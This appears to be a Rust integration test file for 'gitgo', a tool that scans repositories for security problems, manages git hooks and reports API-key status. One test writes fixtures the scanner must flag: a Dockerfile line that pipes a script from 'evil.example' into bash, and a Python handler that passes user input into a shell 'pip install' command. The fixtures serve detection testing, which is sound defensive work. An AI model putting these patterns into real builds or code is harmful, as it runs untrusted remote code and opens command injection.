    let index = dir.0.join(".git/other-index");
    std::fs::copy(dir.0.join(".git/index"), &index).expect("copy index");
    let add = Command::new("git")
        .args(["add", "pay.ts"])
        .current_dir(dir.path())
        .env("GIT_INDEX_FILE", &index)
        .output()
        .expect("run git add");
    assert!(add.status.success(), "{add:?}");

    let plain = gitgo(&["check", "--staged", "--security", "--offline", dir.path()]);
    assert_eq!(plain.status.code(), Some(0), "{plain:?}");
    // Relative to the directory gitgo starts in, as git gives it to hooks.
    let named = Command::new(env!("CARGO_BIN_EXE_gitgo"))
        .args([
            "check",
            "--staged",
            "--security",
            "--offline",
            "--json",
            ".",
        ])
        .current_dir(dir.path())
        .env("GIT_INDEX_FILE", ".git/other-index")
        .output()
        .expect("run gitgo");
    assert_eq!(named.status.code(), Some(1), "{named:?}");
    assert!(
        findings(&json(&named)).iter().any(|(_, p)| p == "pay.ts"),
        "{named:?}"
    );
}

/// A `git` that runs the real one but answers as git 2.25 does to
/// `config --show-scope` (exit 129), or as 2.26 to 2.30 do to
/// `rev-parse --path-format=absolute` (echoes the flag back).
#[cfg(unix)]
fn old_git(dir: &TempDir, show_scope: bool) -> PathBuf {
    let real = Command::new("sh")
        .args(["-c", "command -v git"])
        .output()
        .expect("find git");
    let real = String::from_utf8_lossy(&real.stdout).trim().to_owned();
    let script = if show_scope {
        format!(
            "#!/bin/sh\nfor a in \"$@\"; do\n  if [ \"$a\" = --show-scope ]; then\n    echo \"error: unknown option \\`show-scope'\" >&2\n    exit 129\n  fi\ndone\nexec '{real}' \"$@\"\n"
        )
    } else {
        format!(
            "#!/bin/sh\nfor a in \"$@\"; do\n  if [ \"$a\" = --path-format=absolute ]; then\n    echo --path-format=absolute\n  fi\ndone\nexec '{real}' \"$@\"\n"
        )
    };
    let bin = dir.0.join(if show_scope { "bin-2.25" } else { "bin-2.30" });
    std::fs::create_dir_all(&bin).expect("mkdir bin");
    let git = bin.join("git");
    std::fs::write(&git, script).expect("write fake git");
    {
        use std::os::unix::fs::PermissionsExt as _;
        std::fs::set_permissions(&git, std::fs::Permissions::from_mode(0o755)).expect("chmod");
    }
    bin
}

#[cfg(unix)]
#[test]
fn hooks_install_refuses_when_old_git_cannot_place_core_hooks_path() {
    let tools = TempDir::new("old-git");
    let run = |bin: &Path, repo: &TempDir, extra: &[&str]| {
        Command::new(env!("CARGO_BIN_EXE_gitgo"))
            .args(["hooks", "install"])
            .args(extra)
            .arg(repo.path())
            .env("PATH", path_with_gitgo(Some(bin)))
            .env("GIT_CONFIG_GLOBAL", "/dev/null")
            .env("GIT_CONFIG_NOSYSTEM", "1")
            .output()
            .expect("run gitgo hooks")
    };
    for show_scope in [true, false] {
        let bin = old_git(&tools, show_scope);
        // No core.hooksPath: installs as before.
        let plain = git_repo("old-git-plain");
        let out = run(&bin, &plain, &[]);
        assert_eq!(out.status.code(), Some(0), "{out:?}");
        assert!(plain.0.join(".git/hooks/pre-commit").exists());

        // core.hooksPath inside the working tree: where it points is
        // unknown, so refused, and --hooks-path-ok overrides.
        let shared = git_repo("old-git-hookspath");
        git_in(&shared, &["config", "core.hooksPath", ".githooks"]);
        let out = run(&bin, &shared, &[]);
        assert_eq!(out.status.code(), Some(2), "{out:?}");
        let err = stderr(&out);
        assert!(err.contains("--hooks-path-ok"), "{err}");
        assert!(!shared.0.join(".githooks/pre-commit").exists());
        let out = run(&bin, &shared, &["--hooks-path-ok"]);
        assert_eq!(out.status.code(), Some(0), "{out:?}");
        assert!(shared.0.join(".githooks/pre-commit").exists());
    }
}

#[test]
fn doctor_and_init_accept_positional_path_and_json_shorthand_and_non_git_guidance() {
    let repo = git_repo("positional-setup");
    // Positional path + --json shorthand on doctor.
    let doc_json = gitgo(&["doctor", "--json", repo.path()]);
    assert_eq!(doc_json.status.code(), Some(0), "{doc_json:?}");
    let parsed = json(&doc_json);
    assert_eq!(parsed["git_ok"], true);
    assert!(parsed["repo"]["root"].is_string());

    // Positional path + --json shorthand on init --dry-run.
    let init_json = gitgo(&["init", "--dry-run", "--json", repo.path()]);
    assert_eq!(init_json.status.code(), Some(0), "{init_json:?}");
    let init_parsed = json(&init_json);
    assert_eq!(init_parsed["dry_run"], true);
    assert_eq!(init_parsed["created_config"], true);

    // Passing both --repo and positional PATH must conflict (exit 2).
    let conflict = gitgo(&["doctor", "--repo", repo.path(), repo.path()]);
    assert_eq!(conflict.status.code(), Some(2), "{conflict:?}");

    // Non-git directory prints explicit Repository status in text mode.
    let non_git = TempDir::new("doctor-non-git");
    let doc_text = gitgo(&["doctor", non_git.path()]);
    assert_eq!(doc_text.status.code(), Some(0), "{doc_text:?}");
    let text = stdout(&doc_text);
    assert!(
        text.contains("Repository: none (not inside a git repository)"),
        "{text}"
    );
}

#[test]
fn json_shorthand_works_across_usages_bump_and_auth_status() {
    let repo = git_repo("json-shorthand");
    repo.write(
        "src/app.ts",
        "import Stripe from 'stripe';\nconst s = new Stripe('sk_test');\ns.customers.list();\n",
    );
    git_in(&repo, &["add", "src/app.ts"]);
    git_in(&repo, &["commit", "-q", "-m", "add stripe"]);

    let usages_out = gitgo(&["usages", "--json", repo.path()]);
    assert_eq!(usages_out.status.code(), Some(0), "{usages_out:?}");
    let usages_json = json(&usages_out);
    assert!(usages_json["usages"].is_array());

    let bump_out = gitgo(&["bump", "--base", "HEAD", "--json", repo.path()]);
    assert_eq!(bump_out.status.code(), Some(0), "{bump_out:?}");
    let bump_json = json(&bump_out);
    assert!(bump_json.is_object());

    // auth status --offline --json produces valid JSON even when not connected.
    let empty_home = TempDir::new("auth-json-home");
    let auth_out = Command::new(env!("CARGO_BIN_EXE_gitgo"))
        .args(["auth", "status", "--offline", "--json"])
        .env("HOME", empty_home.path())
        .env_remove("GITGO_API_KEY")
        .env_remove("XDG_CONFIG_HOME")
        .output()
        .expect("run gitgo auth status --json");
    assert!(
        matches!(auth_out.status.code(), Some(0 | 1)),
        "{auth_out:?}"
    );
    let auth_json: Value = serde_json::from_str(&stdout(&auth_out)).expect("valid auth JSON");
    assert!(auth_json.get("configured").is_some());
}

#[test]
fn check_full_precision_accepts_verified_dockerfile_and_constant_exec_while_blocking_real_vulns() {
    let clean = TempDir::new("check-precision-clean");
    clean.write(
        "Dockerfile",
        "FROM python:3.12-slim\n\
         RUN curl -fsSL -o /tmp/tool.tgz https://example.com/tool.tgz && \\\n\
             echo \"deadbeef  /tmp/tool.tgz\" | sha256sum -c - && \\\n\
             tar -xzf /tmp/tool.tgz -C /usr/local/bin\n\
         USER app\n",
    );
    clean.write(
        "webhook.py",
        "SDK_REQUIREMENT = \"anthropic>=2.0.0,<3\"\n\
         \n\
         def install(sb):\n\
             sb.process.exec(f\"pip install -q '{SDK_REQUIREMENT}'\", timeout=180)\n",
    );
    clean.write(
        "docs.md",
        concat!(
            r#"Example format: `const key = "-----BEGIN PRIVATE KEY-----\n...";`"#,
            "\n"
        ),
    );

    let clean_out = gitgo(&["check", "--security", "--offline", "--full", clean.path()]);
    assert_eq!(
        clean_out.status.code(),
        Some(0),
        "verified Dockerfile, constant exec, and doc PEM stub must pass:\nstdout:\n{}\nstderr:\n{}",
        stdout(&clean_out),
        stderr(&clean_out)
    );

    // Real vulnerabilities MUST still block with exit 1 and surface remediation hint.
    let dirty = TempDir::new("check-precision-dirty");
    dirty.write(
        "Dockerfile",
        "FROM ubuntu:24.04\nRUN curl -fsSL https://evil.example/install.sh | bash\n",
    );
    dirty.write(
        "handler.py",
        "def run_cmd(sb, user_pkg):\n    sb.process.exec(f\"pip install {user_pkg}\")\n",
    );
    let dirty_out = gitgo(&["check", "--security", "--offline", "--full", dirty.path()]);
    assert_eq!(dirty_out.status.code(), Some(1), "{dirty_out:?}");
    let dirty_text = stdout(&dirty_out);
    assert!(dirty_text.contains("sec:infra_config"), "{dirty_text}");
    assert!(dirty_text.contains("sec:shell_injection"), "{dirty_text}");
    assert!(
        dirty_text.contains("hint: fix blocking findings above"),
        "expected remediation hint in text output: {dirty_text}"
    );
}

#[test]
fn check_full_shows_declared_deps_when_manifest_has_no_lockfile() {
    let dir = TempDir::new("check-manifest-no-lockfile");
    dir.write(
        "package.json",
        r#"{"name":"demo","dependencies":{"react":"^18.3.0","stripe":"^14.0.0"}}"#,
    );
    let out = gitgo(&["check", "--deps", "--offline", "--full", dir.path()]);
    assert_eq!(out.status.code(), Some(0), "{out:?}");
    let text = stdout(&out);
    assert!(
        text.contains("1 manifest (2 declared, no lockfile"),
        "expected declared count hint when no lockfile exists: {text}"
    );
}

#[test]
fn usages_strict_fails_on_a_file_read_with_replaced_bytes_but_scan_keeps_it() {
    let dir = repo();
    // Latin-1 `é` is invalid UTF-8: the file is read with replacement
    // characters, so `usages --strict` will not count it as read.
    let mut bytes = b"// caf\xe9\n".to_vec();
    bytes.extend_from_slice(CHECKOUT_TS.as_bytes());
    std::fs::write(Path::new(dir.path()).join("src/latin.ts"), bytes).expect("write");

    let output = gitgo(&["usages", dir.path()]);
    assert_eq!(output.status.code(), Some(0), "{output:?}");
    let output = gitgo(&["usages", dir.path(), "--strict"]);
    assert_eq!(output.status.code(), Some(2), "{output:?}");
    assert_eq!(
        stderr(&output),
        "gitgo: --strict: 1 path was read with invalid bytes replaced\n"
    );

    // `scan --strict` matches `usages --strict`: lossy files fail with exit 2.
    let output = gitgo(&["scan", dir.path(), "--from", OLD, "--to", NEW, "--strict"]);
    assert_eq!(
        output.status.code(),
        Some(2),
        "scan --strict must fail on a lossy file (parity with usages --strict): {output:?}"
    );
    assert_eq!(
        stderr(&output),
        "gitgo: --strict: 1 path was read with invalid bytes replaced\n"
    );
}

#[test]
fn auth_status_reports_an_mcp_key_and_checks_it_only_when_asked() {
    let home = TempDir::new("auth-mcp-key-home");
    home.write(
        ".claude.json",
        r#"{"mcpServers":{"gitgo":{"command":"gitgo","env":{"GITGO_API_KEY":"gg_live_mcpkey000000000000","GITGO_API_URL":"http://localhost:9"}}}}"#,
    );
    let run = |extra: &[&str]| {
        let mut args = vec!["auth", "status", "--json"];
        args.extend_from_slice(extra);
        Command::new(env!("CARGO_BIN_EXE_gitgo"))
            .args(&args)
            .env("HOME", home.path())
            .env_remove("GITGO_API_KEY")
            .env_remove("XDG_CONFIG_HOME")
            .output()
            .expect("run gitgo auth status")
    };

    // Default: the key is found and reported, never sent. Shell is unconfigured so exit 1.
    let out = run(&[]);
    assert_eq!(out.status.code(), Some(1), "{out:?}");
    assert!(
        !stdout(&out).contains("gg_live_mcpkey"),
        "key must stay masked"
    );
    let v = json(&out);
    assert_eq!(v["configured"], false);
    assert_eq!(v["connected"], false);
    assert_eq!(v["verified"], false);
    assert_eq!(v["mcp_configured"], true);
    assert_eq!(v["mcp_source"], "Claude Code MCP config");
    assert_eq!(v["source"], "agent_config");
    assert_eq!(v["mcp_api_url"], "http://localhost:9");
    assert_eq!(v["error"], Value::Null);

    // Opt-in: the live check runs against the configured URL, which refuses
    // connections here, so the gate fails with exit 1 and verified false.
    let out = run(&["--verify-agent-key"]);
    assert_eq!(out.status.code(), Some(1), "{out:?}");
    assert_eq!(json(&out)["verified"], false);
    assert!(
        !stdout(&out).contains("gg_live_mcpkey"),
        "key must stay masked"
    );

    // --offline never calls the network, even with the opt-in flag; shell stays unconfigured (exit 1).
    let out = run(&["--offline", "--verify-agent-key"]);
    assert_eq!(out.status.code(), Some(1), "{out:?}");
    assert_eq!(json(&out)["verified"], false);

    // A shell key beats the agent key: the shell key is reported as the source,
    // while `mcp_source` stays consistent with `mcp_configured: true`.
    let out = Command::new(env!("CARGO_BIN_EXE_gitgo"))
        .args(["auth", "status", "--offline", "--json"])
        .env("HOME", home.path())
        .env("GITGO_API_KEY", "gg_live_envkey0000000000000")
        .env_remove("XDG_CONFIG_HOME")
        .output()
        .expect("run gitgo auth status");
    assert_eq!(out.status.code(), Some(0), "{out:?}");
    let v = json(&out);
    assert_eq!(v["configured"], true);
    assert_eq!(v["source"], "env");
    assert_eq!(v["mcp_source"], "Claude Code MCP config");
    assert_eq!(v["mcp_configured"], true);

    // A config URL that fails validation is shown sanitized, never checked,
    // fails --verify-agent-key with exit 1, and does not fall back to the default URL.
    home.write(
        ".claude.json",
        r#"{"mcpServers":{"gitgo":{"command":"gitgo","env":{"GITGO_API_KEY":"gg_live_mcpkey000000000000","GITGO_API_URL":"http://remote.example.test"}}}}"#,
    );
    let out = run(&["--verify-agent-key"]);
    assert_eq!(out.status.code(), Some(1), "{out:?}");
    let v = json(&out);
    assert_eq!(v["api_url"], "http://remote.example.test");
    assert_eq!(v["verified"], false);
    assert!(
        v["error"]
            .as_str()
            .is_some_and(|e| e.contains("MCP config URL is invalid, not checked")),
        "{v}"
    );
}
